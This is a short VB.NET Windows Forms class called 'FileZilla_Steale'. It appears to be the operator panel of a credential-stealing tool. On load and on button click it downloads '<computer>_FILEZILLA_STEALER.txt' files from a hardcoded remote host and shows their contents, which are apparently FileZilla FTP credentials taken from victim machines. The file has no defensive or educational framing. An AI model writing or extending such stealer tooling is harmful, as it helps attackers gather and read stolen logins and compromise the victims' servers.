Public Class FileZilla_Steale
    Private Sub FileZilla_Steale_Load(sender As Object, e As EventArgs) Handles MyBase.Load

        Try

            Dim wc As New System.Net.WebClient
            RichTextBox1.Text = wc.DownloadString("http://mathplusplus.altervista.org/Bestemmiatore/" + My.Settings.Computers.ToString() + "_FILEZILLA_STEALER.txt")

        Catch ex As Exception

        End Try

    End Sub

    Private Sub Button1_Click(sender As Object, e As EventArgs) Handles Button1.Click

        Try

            Dim wc As New System.Net.WebClient
            RichTextBox1.Text = wc.DownloadString("http://mathplusplus.altervista.org/Bestemmiatore/" + My.Settings.Computers.ToString() + "_FILEZILLA_STEALER.txt")

        Catch ex As Exception

        End Try

    End Sub
End Class